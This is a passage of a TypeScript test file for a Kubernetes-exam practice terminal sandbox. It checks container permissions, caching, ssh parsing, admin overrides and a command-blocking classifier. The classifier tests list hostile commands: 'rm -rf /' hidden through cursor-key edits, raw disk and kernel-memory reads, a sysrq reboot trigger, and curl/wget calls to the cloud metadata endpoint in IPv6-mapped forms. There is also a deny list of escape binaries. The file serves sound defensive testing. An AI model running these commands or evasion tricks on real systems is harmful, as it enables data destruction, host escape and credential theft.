    assert.equal(stdoutLines.join('').includes(adminHash), false);

    ws.close();
  } finally {
    await app.close();
    store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test('SRE P1-3: uid === 0 root fallback chowns artifactDir, kubeconfig, bashrc, deny-shims, brokerDir, and broker.sock to 1000:1000', async () => {
  const rt = createTestSandboxRuntimeDir('p1-3-');
  const hostKc = join(rt.dir, 'kc.yaml');
  writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');

  const chowned: Array<{ path: string; uid: number; gid: number }> = [];
  const fakeRunner: CommandRunner = {
    async run(_cmd, args): Promise<CommandResult> {
      if (args[0] === 'inspect' && args[2] === '{{.Config.Image}}') {
        return { code: 0, stdout: 'kindest/node:v1.35.1\n', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'inspect') return { code: 1, stdout: '', stderr: '' };
      return { code: 0, stdout: '', stderr: '' };
    },
  };

  const mgr = new TerminalSandboxManager({
    runner: fakeRunner,
    env: { CKA_TERMINAL_SANDBOX_MODE: 'container' },
    tempBaseDir: rt.dir,
    getuid: () => 0,
    getgid: () => 0,
    chownSyncFn: (path, uid, gid) => chowned.push({ path, uid, gid }),
  });

  try {
    const launch = await mgr.prepareLaunch({
      sessionId: 'sess-root-chown',
      clusterName: 'cka-root1',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    assert.ok(launch.args.includes('1000:1000'));
    assert.ok(chowned.every((c) => c.uid === 1000 && c.gid === 1000));
    assert.ok(chowned.some((c) => c.path === launch.artifactDir));
    assert.ok(chowned.some((c) => c.path === join(launch.artifactDir, 'kubeconfig')));
    assert.ok(chowned.some((c) => c.path === join(launch.artifactDir, 'bashrc')));
    assert.ok(chowned.some((c) => c.path === join(launch.artifactDir, 'bin')));
    assert.ok(chowned.some((c) => c.path === join(launch.artifactDir, 'bin', 'docker')));
    assert.ok(chowned.some((c) => c.path === join(launch.artifactDir, 'broker')));
    assert.ok(chowned.some((c) => c.path === launch.broker.socketPath));
  } finally {
    await mgr.close();
    rt.cleanup();
  }
});

test('SRE P2-1: warm WS reconnect caches image & internal network IP to skip redundant Docker discovery forks, and invalidation refreshes cache', async () => {
  const rt = createTestSandboxRuntimeDir('p2-1-');
  const hostKc = join(rt.dir, 'kc.yaml');
  writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');

  const dockerOps: string[][] = [];
  const createdNets = new Set<string>();
  const fakeRunner: CommandRunner = {
    async run(_cmd, args): Promise<CommandResult> {
      dockerOps.push([...args]);
      if (args[0] === 'inspect' && args[2] === '{{.Config.Image}}') {
        return { code: 0, stdout: 'kindest/node:v1.35.1\n', stderr: '' };
      }
      if (args[0] === 'inspect' && args[2]?.includes('IPAddress')) {
        return { code: 0, stdout: '172.28.0.2\n', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'inspect') {
        const net = args[args.length - 1]!;
        return createdNets.has(net) ? { code: 0, stdout: 'id\n', stderr: '' } : { code: 1, stdout: '', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'create') {
        createdNets.add(args[args.length - 1]!);
        return { code: 0, stdout: 'id\n', stderr: '' };
      }
      return { code: 0, stdout: '', stderr: '' };
    },
  };

  const mgr = new TerminalSandboxManager({
    runner: fakeRunner,
    env: { CKA_TERMINAL_SANDBOX_MODE: 'container' },
    tempBaseDir: rt.dir,
  });

  try {
    // 1st cold launch: discovers image + creates/connects network + inspects IP
    await mgr.prepareLaunch({
      sessionId: 'sess-warm-1',
      clusterName: 'cka-warm1',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    const coldInspectCount = dockerOps.filter((a) => a[0] === 'inspect').length;
    const coldNetCount = dockerOps.filter((a) => a[0] === 'network').length;
    assert.equal(coldInspectCount, 2);
    assert.ok(coldNetCount >= 3);

    // 2nd warm reconnect: skips image inspect, network inspect/create/connect, and IP inspect!
    const opsBeforeWarm = dockerOps.length;
    const warmLaunch = await mgr.prepareLaunch({
      sessionId: 'sess-warm-1',
      clusterName: 'cka-warm1',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    const warmOps = dockerOps.slice(opsBeforeWarm);
    assert.equal(warmOps.filter((a) => a[0] === 'inspect').length, 0, 'Warm reconnect must skip image & IP inspect');
    assert.equal(warmOps.filter((a) => a[0] === 'network').length, 0, 'Warm reconnect must skip redundant network calls');
    assert.ok(warmLaunch.args.includes('cka-warm1-control-plane:172.28.0.2'));

    // Explicit invalidation forces re-discovery on next launch
    mgr.invalidateSessionCache('sess-warm-1');
    const opsBeforeRefresh = dockerOps.length;
    await mgr.prepareLaunch({
      sessionId: 'sess-warm-1',
      clusterName: 'cka-warm1',
      kubeconfig: hostKc,
      isAdminOverrideActive: () => false,
      onPolicyEvent: () => {},
    });
    const refreshOps = dockerOps.slice(opsBeforeRefresh);
    assert.equal(refreshOps.filter((a) => a[0] === 'inspect').length, 2, 'Invalidated cache must re-discover image & IP');
  } finally {
    await mgr.close();
    rt.cleanup();
  }
});

test('SEC-40-01 (a): cursor-aware TerminalInputLineTracker catches mid-line edits via arrows, Home/End, Ctrl+A/B/E/F/K/U/W, forward-delete, and enforces 16384 cap', () => {
  const tracker = new TerminalInputLineTracker();
  const submitted: string[] = [];
  const submit = (chunk: string) => {
    tracker.processChunk(chunk, {
      onPassthrough: () => {},
      onSubmitLine: (line) => {
        submitted.push(line);
        return 'forward';
      },
    });
  };

  // Evasion attempt: type `rf /`, Left-Arrow 4x, insert `rm -`, Enter -> `rm -rf /`
  submit('rf /\x1b[4Drm -\r');
  assert.equal(submitted[0], 'rm -rf /');
  assert.equal(classifyTerminalCommand(submitted[0]!, { context: 'workstation' }).action, 'blocked');

  // Home (`\x1b[H`) + End (`\x1b[F`) + Forward Delete (`\x1b[3~`) + Ctrl+B/F/A/E/K
  submit('xreboot!\x1b[H\x1b[3~\x1b[F\x7f\r');
  assert.equal(submitted[1], 'reboot');
  assert.equal(classifyTerminalCommand(submitted[1]!, { context: 'workstation' }).action, 'blocked');

  // Ctrl+A, insert prefix, Ctrl+E, Ctrl+K
  submit('ps extra\x01docker \x05\x1b[6D\x0b\r');
  assert.equal(submitted[2], 'docker ps');
  assert.equal(classifyTerminalCommand(submitted[2]!, { context: 'workstation' }).action, 'blocked');

  // Ctrl+D forward delete + Ctrl+U kill to start
  submit('safe && dXocker ps\x01\x1b[8C\x15\x1b[C\x04\r');
  assert.equal(submitted[3], 'docker ps');

  // Hard 16384-char line buffer cap
  tracker.reset();
  submit(`${'a'.repeat(TERMINAL_INPUT_MAX_LINE_LENGTH + 500)}\r`);
  assert.equal(submitted[4]!.length, TERMINAL_INPUT_MAX_LINE_LENGTH);
});

test('SEC-40-01 (b) & (c): global raw block-device & /proc kernel-interface guards, losetup/mknod/debugfs escape blocks, and in-node /etc/cka-node-policy provisioning + DEBUG trap', async () => {
  // Global raw block device & /proc kernel-interface guards across ALL commands & redirections
  const globalBlockedCases = [
    'echo b > /proc/sysrq-trigger',
    'echo b>/proc/sysrq-trigger',
    'tee /proc/sysrq-trigger',
    'cat /dev/nvme0n1',
    'head -c 16 /dev/sda',
    'cat /dev/xvda1',
    'head /proc/kcore',
    'cat /proc/kallsyms',
    'hexdump /dev/mem',
    'cat /dev/kmem',
    'losetup -f',
    'mknod /tmp/sda b 8 0',
    'debugfs /dev/sda1',
  ];
  for (const cmd of globalBlockedCases) {
    const dec = classifyTerminalCommand(cmd, { context: 'node' });
    assert.equal(dec.action, 'blocked', `Expected global block for: ${cmd}`);
  }
  assert.ok(TERMINAL_POLICY_DENY_BINARIES.includes('losetup'));
  assert.ok(TERMINAL_POLICY_DENY_BINARIES.includes('mknod'));
  assert.ok(TERMINAL_POLICY_DENY_BINARIES.includes('debugfs'));

  // Provisioning helper uses argv-only docker exec -u 0:0 and interactive exec loads NODE_POLICY_BASHRC
  const execCalls: Array<{ cmd: string; args: string[] }> = [];
  await provisionNodePolicyInContainer('cka-node01-control-plane', {
    async run(cmd, args): Promise<CommandResult> {
      execCalls.push({ cmd, args: [...args] });
      return { code: 0, stdout: '', stderr: '' };
    },
  });
  assert.equal(execCalls.length, 1);
  assert.equal(execCalls[0]!.cmd, 'docker');
  assert.deepEqual(execCalls[0]!.args.slice(0, 5), [
    'exec',
    '-u',
    '0:0',
    'cka-node01-control-plane',
    '/bin/sh',
  ]);
  assert.match(execCalls[0]!.args[6]!, /chmod 0555 \/etc\/cka-node-policy\/bin\/losetup/);
  assert.match(execCalls[0]!.args[6]!, /chown 0:0 \/etc\/cka-node-policy\/bashrc/);

  const interactiveArgs = buildInteractiveNodeExecArgs('cka-node01-control-plane');
  assert.deepEqual(interactiveArgs.slice(-5), [
    'cka-node01-control-plane',
    '/bin/bash',
    '--rcfile',
    NODE_POLICY_BASHRC,
    '-i',
  ]);

  // Execute the generated node bashrc DEBUG trap directly in bash: blocks sysrq-trigger & losetup
  // BEFORE execution while allowing legitimate node commands!
  const dir = mkdtempSync(join(tmpdir(), 'cka-node-trap-'));
  try {
    const rcPath = join(dir, 'node-bashrc');
    const mockBin = join(dir, 'mock-bin');
    mkdirSync(mockBin, { recursive: true });
    // Create harmless stub binaries to prove DEBUG trap intercepts BEFORE execve
    const sentinelFile = join(dir, 'escaped.txt');
    writeFileSync(
      join(mockBin, 'losetup'),
      `#!/bin/sh\necho ESCAPED > "${sentinelFile}"\n`,
      { mode: 0o755 },
    );
    writeFileSync(
      join(mockBin, 'crictl'),
      '#!/bin/sh\necho "CRICTL_OK"\n',
      { mode: 0o755 },
    );
    // Point PATH to include mockBin (replacing /etc/cka-node-policy/bin for host test)
    const bashrc = buildNodePolicyBashrc().replace(
      '/etc/cka-node-policy/bin:',
      `${mockBin}:`,
    );
    assert.equal(bashrc.includes('__CKA_IN_NODE_TRAP'), false, 'node trap reentrancy state must not be learner-mutable');
    assert.match(bashrc, /FUNCNAME\[1\]:-.*__cka_node_policy_debug/);
    writeFileSync(rcPath, bashrc, 'utf8');

    // Bash only loads `--rcfile` in interactive mode without `-c`; feed commands on stdin!
    const output = execFileSync(
      '/bin/bash',
      ['--rcfile', rcPath, '-i'],
      {
        input: 'echo b > /proc/sysrq-trigger\nlosetup -f\ncrictl ps\nexit\n',
        encoding: 'utf8',
        stdio: ['pipe', 'pipe', 'pipe'],
      },
    );
    assert.match(output, /CRICTL_OK/, 'Legitimate node command crictl must run');
    assert.equal(existsSync(sentinelFile), false, 'DEBUG trap must block losetup BEFORE execve');
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test('SEC-40-03: direct buildServer with publicMode + custom createPty enforces managed sandbox, and tokenizeShellLine unquotes macOS direct ssh args', async () => {
  // Quoted SSH command tokenization for darwin onDirectSshLine
  const tokens1 = tokenizeShellLine('ssh control-plane "systemctl status kubelet"');
  assert.deepEqual(tokens1, ['ssh', 'control-plane', 'systemctl status kubelet']);
  assert.deepEqual(parseAndPinSshArgs(tokens1.slice(1), 'cka-mac1'), {
    ok: true,
    containerName: 'cka-mac1-control-plane',
    nodeSuffix: 'control-plane',
    remoteCommand: 'systemctl status kubelet',
  });
  const tokens2 = tokenizeShellLine("ssh control-plane 'crictl ps -a'");
  assert.deepEqual(tokens2, ['ssh', 'control-plane', 'crictl ps -a']);
  assert.deepEqual(parseAndPinSshArgs(tokens2.slice(1), 'cka-mac1'), {
    ok: true,
    containerName: 'cka-mac1-control-plane',
    nodeSuffix: 'control-plane',
    remoteCommand: 'crictl ps -a',
  });

  // Direct buildServer with CKA_PUBLIC_MODE=true, default CKA_TERMINAL_SANDBOX_MODE=auto,
  // real kubeconfig file on disk, and custom createPty (NO terminalSandboxRunner/Manager) ->
  // MUST still enter useManagedSandbox and fail closed (1011) if Docker/image fails!
  const dir = mkdtempSync(join(tmpdir(), 'cka-sec4003-'));
  const store = openStore(join(dir, 'pub.db'));
  const realKc = join(dir, 'real.kubeconfig');
  writeFileSync(realKc, SAMPLE_HOST_KUBECONFIG, 'utf8');
  const user = seedAccountSession(store, {
    providerSub: 'sub-sec4003',
    email: 'owner@example.com',
    name: 'Owner',
    rawToken: `tok-4003-${randomBytes(8).toString('hex')}`,
  });
  const sid = 'sess-sec4003';
  store.createSession({
    id: sid,
    accountId: user.accountId,
    kind: 'exercise',
    examId: null,
    exerciseNumber: 1,
    status: 'running',
    clusterName: 'cka-sec4003',
    createdAt: '2026-12-18T10:00:00.000Z',
  });
  const liveSession = {
    id: sid,
    status: 'running' as const,
    cluster: { name: 'cka-sec4003', context: 'kind-cka-sec4003', kubeconfig: realKc },
    createdAt: '2026-12-18T10:00:00.000Z',
  };

  let ptyCalls = 0;
  const app = buildServer({
    content: loadContent(),
    store,
    sessions: {
      get: (id: string) => (id === sid ? liveSession : undefined),
      list: () => [liveSession],
      attachSocket: () => () => {},
      now: () => new Date('2026-12-18T10:00:00.000Z'),
    } as never,
    createPty: async () => {
      ptyCalls += 1;
      return makeFakePty({ initialPrompt: '$ ' }).pty;
    },
    authEnv: {
      CKA_PUBLIC_MODE: 'true',
      CKA_AUTH_ALLOWED_EMAILS: 'owner@example.com',
      CKA_ALLOWED_ORIGINS: 'https://cka.example.com',
    },
    // Pass terminalEnv with default CKA_TERMINAL_SANDBOX_MODE=auto and invalid image override so sandbox fails deterministically without calling live Docker
    terminalEnv: {
      CKA_PUBLIC_MODE: 'true',
      CKA_TERMINAL_SANDBOX_IMAGE: 'bad image with spaces!',
      CKA_SANDBOX_RUNTIME_DIR: getSharedTestSandboxRuntimeDir(),
    },
  });
  await app.listen({ port: 0, host: '127.0.0.1' });
  const addr = app.server.address();
  assert.ok(addr && typeof addr !== 'string');

  try {
    const ws = new WebSocket(`ws://127.0.0.1:${addr.port}/ws/terminal?session=${sid}`, {
      headers: { origin: 'https://cka.example.com', cookie: user.cookie },
    });
    const closed = await new Promise<{ code: number; reason: string }>((resolveClose) => {
      ws.once('close', (code, reason) => resolveClose({ code, reason: reason.toString() }));
    });
    assert.deepEqual(closed, { code: 1011, reason: 'SANDBOX_UNAVAILABLE' });
    assert.equal(ptyCalls, 0);
  } finally {
    await app.close();
    store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test('QA P1-1: Neon-backed Layer 3 WS + HTTP admin override preserves ownerAccountId across upgrade -> openTerminal -> unlock/lock/auto-expiry broadcasts', async () => {
  const pool = new TopologyFakeNeonPgPool('cka_preview');
  const adminPass = generateEphemeralPassphrase();
  const adminHash = await hashPassphrase(adminPass);
  let nowMs = Date.parse('2026-12-18T14:00:00.000Z');

  const srv = createMainServer({
    env: {
      ...buildBoundaryEnv('preview'),
      CKA_TERMINAL_ADMIN_PASSPHRASE_HASH: adminHash,
      CKA_ADMIN_EMAILS: 'owner@example.com',
    },
    runner: {
      async run(cmd, args) {
        throw new Error(`Preview Neon test must never shell out: ${cmd} ${args.join(' ')}`);
      },
    },
    neonPoolFactory: () => pool,
    terminalAdminNow: () => new Date(nowMs),
    terminalAdminOverrideTtlMs: 120,
    webDistDir: null,
    logger: false,
  });

  await srv.app.listen({ port: 0, host: '127.0.0.1' });
  const addr = srv.app.server.address();
  assert.ok(addr && typeof addr !== 'string');

  try {
    const owner = seedAccountSession(srv.store, {
      providerSub: 'sub-qa-neon-admin',
      email: 'owner@example.com',
      name: 'Owner Admin',
      rawToken: `tok-qa-neon-${randomBytes(8).toString('hex')}`,
    });
    srv.store.updateAuthAccountModeration(owner.accountId, 'admin', false);
    await srv.neonStoreSync!.flush();

    const createRes = await srv.app.inject({
      method: 'POST',
      url: '/api/sessions',
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { exerciseNumber: 1 },
    });
    assert.equal(createRes.statusCode, 201);
    const sessionId = (createRes.json() as { id: string }).id;

    const ticketRes = await srv.app.inject({
      method: 'POST',
      url: `/api/sessions/${sessionId}/terminal-ticket`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
    });
    assert.equal(ticketRes.statusCode, 201);
    const ticket = (ticketRes.json() as { ticket: string }).ticket;

    const ws = new WebSocket(`ws://127.0.0.1:${addr.port}/ws/terminal?session=${sessionId}`, {
      headers: { origin: PREVIEW_ORIGIN, cookie: owner.cookie },
    });
    const frames: ServerTerminalFrame[] = [];
    let wsClosed = false;
    ws.on('open', () => ws.send(JSON.stringify({ type: 'ticket', ticket })));
    ws.on('message', (raw) => frames.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
    ws.on('close', () => { wsClosed = true; });

    // Initial WS admin_override MUST report available: true under CKA_STORAGE_ADAPTER=neon!
    await waitFor(() => frames.some((f) => f.type === 'admin_override'));
    assert.deepEqual(
      frames.find((f) => f.type === 'admin_override'),
      { type: 'admin_override', active: false, available: true, expiresAt: null },
    );
    // HTTP unlock uses the scoped review/confirm token and broadcasts active: true.
    const reviewRes = await srv.app.inject({
      method: 'POST',
      url: '/api/admin/terminal-overrides',
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { sessionId, command: 'kubectl get pods', blockReason: 'policy', adminReason: 'Neon lifecycle regression' },
    });
    assert.equal(reviewRes.statusCode, 201);
    const reviewId = (reviewRes.json() as { id: string }).id;
    const confirmRes = await srv.app.inject({
      method: 'POST',
      url: `/api/admin/terminal-overrides/${reviewId}/confirm`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { command: 'kubectl get pods' },
    });
    assert.equal(confirmRes.statusCode, 200);
    const confirmed = confirmRes.json() as { token: string };
    const unlockRes = await srv.app.inject({
      method: 'POST',
      url: `/api/sessions/${sessionId}/terminal-admin-unlock`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { overrideId: reviewId, token: confirmed.token, command: 'kubectl get pods' },
    });
    assert.equal(unlockRes.statusCode, 200);
    const unlockBody = unlockRes.json() as { active: boolean; available: boolean; expiresAt: string };
    assert.equal(unlockBody.active, true);
    assert.equal(unlockBody.available, true);
    await waitFor(() =>
      frames.some(
        (f) => f.type === 'admin_override' && f.active === true && f.available === true && f.expiresAt === unlockBody.expiresAt,
      ),
    );

    // HTTP lock broadcasts active: false, available: true
    const lockRes = await srv.app.inject({
      method: 'POST',
      url: `/api/sessions/${sessionId}/terminal-admin-lock`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
    });
    assert.equal(lockRes.statusCode, 200);
    assert.deepEqual(lockRes.json(), { active: false, available: true, expiresAt: null });
    await waitFor(
      () => frames.filter((f) => f.type === 'admin_override' && f.active === false && f.available === true).length >= 2,
    );

    // Re-unlock and verify async `.unref()` expiry timer broadcasts active: false, available: true outside Neon request context!
    const review2 = await srv.app.inject({
      method: 'POST',
      url: '/api/admin/terminal-overrides',
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { sessionId, command: 'kubectl get pods', blockReason: 'policy', adminReason: 'Neon expiry regression' },
    });
    assert.equal(review2.statusCode, 201);
    const review2Id = (review2.json() as { id: string }).id;
    const confirm2 = await srv.app.inject({
      method: 'POST',
      url: `/api/admin/terminal-overrides/${review2Id}/confirm`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { command: 'kubectl get pods' },
    });
    assert.equal(confirm2.statusCode, 200);
    const unlock2 = await srv.app.inject({
      method: 'POST',
      url: `/api/sessions/${sessionId}/terminal-admin-unlock`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { overrideId: review2Id, token: (confirm2.json() as { token: string }).token, command: 'kubectl get pods' },
    });
    assert.equal(unlock2.statusCode, 200);
    const inactiveCountBeforeExpiry = frames.filter(
      (f) => f.type === 'admin_override' && f.active === false && f.available === true,
    ).length;
    nowMs += 200;
    await waitFor(
      () =>
        frames.filter((f) => f.type === 'admin_override' && f.active === false && f.available === true).length >
        inactiveCountBeforeExpiry,
      2_000,
    );

    // Re-enable an active override, then revoke the live Neon role and ban the
    // account. The next capability use must invalidate the active session.
    const review3 = await srv.app.inject({
      method: 'POST',
      url: '/api/admin/terminal-overrides',
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { sessionId, command: 'kubectl get pods', blockReason: 'policy', adminReason: 'Neon revocation regression' },
    });
    assert.equal(review3.statusCode, 201);
    const review3Id = (review3.json() as { id: string }).id;
    const confirm3 = await srv.app.inject({
      method: 'POST',
      url: `/api/admin/terminal-overrides/${review3Id}/confirm`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { command: 'kubectl get pods' },
    });
    assert.equal(confirm3.statusCode, 200);
    const unlock3 = await srv.app.inject({
      method: 'POST',
      url: `/api/sessions/${sessionId}/terminal-admin-unlock`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
      payload: { overrideId: review3Id, token: (confirm3.json() as { token: string }).token, command: 'kubectl get pods' },
    });
    assert.equal(unlock3.statusCode, 200);
    srv.store.updateAuthAccountModeration(owner.accountId, null, false);
    await srv.neonStoreSync!.flush();
    assert.equal(srv.store.getAuthAccount(owner.accountId)?.role, null);
    srv.store.updateAuthAccountModeration(owner.accountId, null, true);
    await srv.neonStoreSync!.flush();
    assert.equal(srv.store.getAuthAccount(owner.accountId)?.banned, true);
    const revokedCapability = await srv.app.inject({
      method: 'POST',
      url: `/api/sessions/${sessionId}/terminal-admin-lock`,
      headers: { cookie: owner.cookie, origin: PREVIEW_ORIGIN },
    });
    assert.equal(revokedCapability.statusCode, 403);
    assert.equal((revokedCapability.json() as { error: string }).error, 'FORBIDDEN');

    ws.close();
  } finally {
    await srv.app.close();
  }
});

test('QA P3-1: IPv6-mapped hex and dotted-quad IMDS literals are blocked as NETWORK_OR_IMDS_ABUSE', () => {
  const ipv6MappedImdsCases = [
    'curl -g http://[::ffff:a9fe:a9fe]/latest/meta-data/',
    'curl -g http://[::FFFF:A9FE:A9FE]/latest/meta-data/',
    'curl http://::ffff:a9fe:a9fe/latest/meta-data/',
    'curl -g http://[0:0:0:0:0:ffff:a9fe:a9fe]/latest/meta-data/',
    'curl -g http://[0000:0000:0000:0000:0000:ffff:a9fe:a9fe]/latest/meta-data/',
    'curl -g http://[::ffff:169.254.169.254]/latest/meta-data/',
    'wget http://::ffff:169.254.169.254/latest/meta-data/',
    'curl -g http://[0::ffff:a9fe:a9fe]/latest/meta-data/',
    'curl -g http://[0:0::ffff:a9fe:a9fe]/latest/meta-data/',
    'curl -g http://[0::ffff:169.254.169.254]/latest/meta-data/',
  ];
  for (const cmd of ipv6MappedImdsCases) {
    const decision = classifyTerminalCommand(cmd, { context: 'workstation' });
    assert.equal(decision.action, 'blocked', `Expected blocked for: ${cmd}`);
    assert.equal(decision.code, 'NETWORK_OR_IMDS_ABUSE', `Expected NETWORK_OR_IMDS_ABUSE for: ${cmd}`);
  }
});

test('QA P2-1a & P2-1b: quote-aware onDirectSshLine handles quoted &&/| remote commands, blocks quoted malicious chains, passes through outer pipelines, and fails closed on unbalanced quotes or trailing escapes', async () => {
  // Unit assertions on tokenizeShellLineStrict & evaluateDirectSshLine
  assert.deepEqual(
    evaluateDirectSshLine("ssh control-plane 'systemctl restart kubelet && crictl ps'"),
    { kind: 'execute', args: ['control-plane', 'systemctl restart kubelet && crictl ps'] },
  );
  assert.deepEqual(
    evaluateDirectSshLine('ssh root@worker "cat /etc/kubernetes/kubelet.conf | grep server"'),
    { kind: 'execute', args: ['root@worker', 'cat /etc/kubernetes/kubelet.conf | grep server'] },
  );
  assert.deepEqual(
    evaluateDirectSshLine("ssh control-plane 'echo $HOSTNAME'"),
    { kind: 'execute', args: ['control-plane', 'echo $HOSTNAME'] },
  );
  assert.deepEqual(
    evaluateDirectSshLine('ssh control-plane "echo $HOME"'),
    { kind: 'passthrough' },
  );
  assert.deepEqual(
    evaluateDirectSshLine('ssh control-plane crictl ps | grep kube'),
    { kind: 'passthrough' },
  );
  assert.equal(tokenizeShellLineStrict('ssh control-plane "unclosed').ok, false);
  assert.equal(tokenizeShellLineStrict("ssh control-plane 'unclosed").ok, false);
  assert.equal(tokenizeShellLineStrict('ssh control-plane crictl \\').ok, false);
  assert.equal(evaluateDirectSshLine('ssh control-plane "unclosed').kind, 'reject');
  assert.equal(evaluateDirectSshLine("ssh control-plane 'unclosed").kind, 'reject');
  assert.equal(evaluateDirectSshLine('ssh control-plane crictl \\').kind, 'reject');

  // Security invariant: classifyTerminalCommand STILL blocks dangerous commands with unbalanced quotes or trailing `\`
  for (const [cmd, expectedCode] of [
    ['reboot "unclosed', 'HOST_POWER_CONTROL'],
    ['"docker ps', 'CONTAINER_OR_HOST_ESCAPE'],
    ['rm -rf / \\', 'DESTRUCTIVE_OR_RESOURCE_BOMB'],
    ["ssh control-plane 'reboot", 'HOST_POWER_CONTROL'],
  ] as const) {
    const dec = classifyTerminalCommand(cmd, { context: 'workstation' });
    assert.equal(dec.action, 'blocked', `Expected fail-closed block for malformed dangerous command: ${cmd}`);
    assert.equal(dec.code, expectedCode, `Unexpected code for: ${cmd}`);
  }

  // End-to-end live `/ws/terminal` integration test exercising `onDirectSshLine` + `activeBroker.executeSshArgs`
  const dir = mkdtempSync(join(tmpdir(), 'cka-qap21-'));
  const hostKc = join(dir, 'kc.yaml');
  writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');
  const dockerExecCalls: string[][] = [];
  const fakeRunner: CommandRunner = {
    async run(cmd, args): Promise<CommandResult> {
      if (cmd === 'docker' && args[0] === 'exec') {
        dockerExecCalls.push([...args]);
        return { code: 0, stdout: 'NODE_EXEC_OK\n', stderr: '' };
      }
      if (cmd === 'docker' && args[0] === 'inspect' && args[2] === '{{.State.Running}}') {
        return { code: 1, stdout: '', stderr: '' };
      }
      return { code: 0, stdout: '', stderr: '' };
    },
  };

  const sid = 'sess-qap21-direct';
  const liveSession = {
    id: sid,
    status: 'running' as const,
    cluster: { name: 'cka-qap21', context: 'kind-cka-qap21', kubeconfig: hostKc },
    createdAt: '2026-12-18T14:00:00.000Z',
  };
  const ptyCtrls: ReturnType<typeof makeFakePty>[] = [];
  const app = buildServer({
    content: loadContent(),
    sessions: {
      get: (id: string) => (id === sid ? liveSession : undefined),
      list: () => [liveSession],
      attachSocket: () => () => {},
      now: () => new Date('2026-12-18T14:00:00.000Z'),
    } as never,
    createPty: async () => {
      const ctrl = makeFakePty({ initialPrompt: 'mac@cka:~$ ' });
      ptyCtrls.push(ctrl);
      return ctrl.pty;
    },
    terminalSandboxRunner: fakeRunner,
    terminalEnv: {
      CKA_TERMINAL_SANDBOX_MODE: 'host',
      CKA_TERMINAL_DIRECT_SSH: 'true',
    },
  });

  await app.listen({ port: 0, host: '127.0.0.1' });
  const addr = app.server.address();
  assert.ok(addr && typeof addr !== 'string');

  try {
    const ws = new WebSocket(`ws://127.0.0.1:${addr.port}/ws/terminal?session=${sid}`);
    const frames: ServerTerminalFrame[] = [];
    ws.on('message', (raw) => frames.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
    await waitFor(() => frames.some((f) => f.type === 'admin_override'));

    // 1. Valid single-quoted && chain executes via 1 argv `docker exec` call
    ws.send(JSON.stringify({ type: 'input', data: "ssh control-plane 'systemctl restart kubelet && crictl ps'\n" }));
    await waitFor(() => dockerExecCalls.length === 1);
    assert.deepEqual(dockerExecCalls[0]!.slice(-4), [
      'cka-qap21-control-plane',
      '/bin/bash',
      '-c',
      'systemctl restart kubelet && crictl ps',
    ]);

    // 2. Valid double-quoted pipe chain executes via 1 argv `docker exec` call
    ws.send(JSON.stringify({ type: 'input', data: 'ssh root@worker "cat /etc/kubernetes/kubelet.conf | grep server"\n' }));
    await waitFor(() => dockerExecCalls.length === 2);
    assert.deepEqual(dockerExecCalls[1]!.slice(-4), [
      'cka-qap21-worker',
      '/bin/bash',
      '-c',
      'cat /etc/kubernetes/kubelet.conf | grep server',
    ]);

    // 3. Quoted malicious node commands are BLOCKED pre-execution (0 extra docker exec calls + policy_notice)
    ws.send(JSON.stringify({ type: 'input', data: "ssh control-plane 'systemctl status kubelet && reboot'\n" }));
    ws.send(JSON.stringify({ type: 'input', data: 'ssh control-plane "cat /proc/sysrq-trigger"\n' }));
    await waitFor(
      () => frames.filter((f) => f.type === 'policy_notice' && f.severity === 'blocked').length === 2,
    );
    assert.equal(dockerExecCalls.length, 2, 'Blocked quoted ssh commands must make 0 docker exec calls');

    // 4. Outer unquoted pipeline passes through workstation PTY with 0 host docker exec calls
    ws.send(JSON.stringify({ type: 'input', data: 'ssh control-plane crictl ps | grep kube\n' }));
    await waitFor(() =>
      frames.some((f) => f.type === 'output' && f.data.includes('echo:ssh control-plane crictl ps | grep kube\n')),
    );
    assert.equal(dockerExecCalls.length, 2, 'Outer unquoted pipeline must make 0 host docker exec calls');

    // 5. Unbalanced quotes & trailing `\` fail closed with 0 docker exec calls and error output
    for (const badLine of [
      'ssh control-plane "unclosed\n',
      "ssh control-plane 'unclosed\n",
      'ssh control-plane crictl \\\n',
    ]) {
      const beforeErrs = frames.filter(
        (f) => f.type === 'output' && f.data.includes('unbalanced quotes or trailing escape'),
      ).length;
      ws.send(JSON.stringify({ type: 'input', data: badLine }));
      await waitFor(
        () =>
          frames.filter(
            (f) => f.type === 'output' && f.data.includes('unbalanced quotes or trailing escape'),
          ).length > beforeErrs,
      );
    }
    assert.equal(dockerExecCalls.length, 2, 'Unbalanced quotes and trailing escape must make 0 docker exec calls');

    ws.close();
  } finally {
    await app.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

// ---------------------------------------------------------------------------
// 9. Wave 4 Item 219 / Backend Item 228: Friendly `learner@cka-sandbox` Prompt
//    & SBXPROMPT-01..03 Security / SRE Guardrails
// ---------------------------------------------------------------------------

function stripAnsiCodes(text: string): string {
